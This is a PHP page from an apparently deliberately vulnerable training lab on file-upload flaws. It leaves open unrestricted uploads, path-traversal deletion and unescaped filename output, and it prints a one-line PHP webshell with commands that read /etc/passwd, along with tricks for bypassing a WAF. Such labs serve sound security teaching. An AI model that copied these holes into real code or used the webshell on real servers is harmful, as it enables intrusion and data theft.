<?php
session_start();
require_once '../config.php';

// 文件上传漏洞模块
$msg = '';

// ====== 漏洞1：无限制文件上传 ======
if (isset($_FILES['file'])) {
    $upload_dir = '../uploads/';
    $filename = basename($_FILES['file']['name']); // 仅取basename，未检查扩展名！
    $target = $upload_dir . $filename;

    if (move_uploaded_file($_FILES['file']['tmp_name'], $target)) {
        $msg = "✅ 文件上传成功！路径: <a href='../uploads/$filename' style='color:#ffaa00;'>uploads/$filename</a>";
    } else {
        $msg = "❌ 上传失败";
    }
}

// ====== 漏洞2：删除文件（路径穿越） ======
if (isset($_GET['delete'])) {
    $file_to_delete = '../uploads/' . $_GET['delete']; // 未过滤路径遍历！
    if (file_exists($file_to_delete)) {
        unlink($file_to_delete);
        $msg = "✅ 已删除: " . htmlspecialchars($_GET['delete']);
    }
}

// 列出已上传文件
$uploaded_files = glob('../uploads/*');
?>
<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>📤 文件上传漏洞 - 靶场</title>
<link rel="stylesheet" href="../assets/style.css">
</head>
<body>
<div class="container">
    <h1>📤 文件上传漏洞</h1>
    <div class="vuln-card">
        <h2>📖 漏洞说明</h2>
        <p>上传没有任何扩展名/类型过滤，可上传 PHP Webshell。结合缓存欺骗可持久化后门。</p>
    </div>

    <?php if ($msg): ?>
    <div style="color:#00ff88;background:#0a0e17;padding:10px;border-radius:6px;margin:15px 0;"><?= $msg ?></div>
    <?php endif; ?>

    <div class="section">
        <h2>📤 上传文件</h2>
        <form method="POST" enctype="multipart/form-data" style="margin:15px 0;">
            <input type="file" name="file" style="color:#e0e0e0;">
            <button type="submit">上传</button>
        </form>

        <div class="exploit-box">
            <h3>💥 EXP：上传WebShell</h3>
            <pre>创建一个 shell.php 文件：
&lt;?php system($_GET['cmd']); ?&gt;

上传后访问：
http://靶场/uploads/shell.php?cmd=whoami
http://靶场/uploads/shell.php?cmd=cat /etc/passwd

# 绕过WAF（如果存在）：
# 修改 Content-Type: image/jpeg
# 文件头加 GIF89a
# 双重扩展名: shell.php.jpg
# .htaccess 绕过: .htaccess + shell.png</pre>
        </div>
    </div>

    <div class="section">
        <h2>📋 已上传文件</h2>
        <?php if (!empty($uploaded_files)): ?>
        <ul style="list-style:none;padding:0;">
            <?php foreach ($uploaded_files as $f): $name = basename($f); ?>
            <li style="padding:5px 0;border-bottom:1px solid #1e2a45;">
                <a href="../uploads/<?= $name ?>" style="color:#4488ff;"><?= $name ?></a>
                <a href="?delete=<?= $name ?>" style="color:#ff4444;margin-left:20px;font-size:12px;" onclick="return confirm('确定删除?')">[删除]</a>
            </li>
            <?php endforeach; ?>
        </ul>
        <?php else: ?>
        <p style="color:#667788;">暂无上传文件</p>
        <?php endif; ?>
    </div>

    <p><a href="../">← 返回首页</a></p>
</div>
</body>
</html>
